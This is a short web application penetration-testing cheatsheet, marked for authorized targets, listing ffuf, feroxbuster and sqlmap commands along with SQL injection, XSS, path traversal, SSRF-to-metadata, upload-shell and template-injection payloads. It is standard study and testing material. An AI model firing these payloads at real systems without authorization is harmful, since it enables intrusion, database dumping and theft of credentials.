# Cheatsheet — Web Application Testing (OWASP). Authorized targets only.
```bash
export URL=http://10.10.10.10
```
## Content discovery
```bash
feroxbuster -u $URL -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -x php,txt,html
ffuf -u $URL/FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt
```
## Virtual hosts / subdomain fuzzing
```bash
ffuf -u $URL -H "Host: FUZZ.example.com" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs 0
```
## Parameters
```bash
ffuf -u "$URL/page?FUZZ=1" -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -fs 0
```
## SQL injection
```bash
sqlmap -u "$URL/item?id=1" --batch --dbs          # enumerate DBs
sqlmap -u "$URL/item?id=1" --batch -D app -T users --dump
```
Manual test: `' OR '1'='1' -- -`  |  union: `' UNION SELECT 1,2,3-- -`
## XSS (reflected)
```
<script>alert(document.domain)</script>
"><img src=x onerror=alert(1)>
```
## LFI / path traversal
```
$URL/page?file=../../../../etc/passwd
$URL/page?file=php://filter/convert.base64-encode/resource=index
```
## SSRF — point server at internal/metadata
```
$URL/fetch?url=http://169.254.169.254/latest/meta-data/
```
## File upload — get a shell (see revshells sheet)
Upload `shell.php`, bypass filters with `.phtml`, `.php.jpg`, magic bytes.
## SSTI — `${7*7}` / `{{7*7}}` renders 49 → template injection
**Next:** `hopeup sheet exploitation`
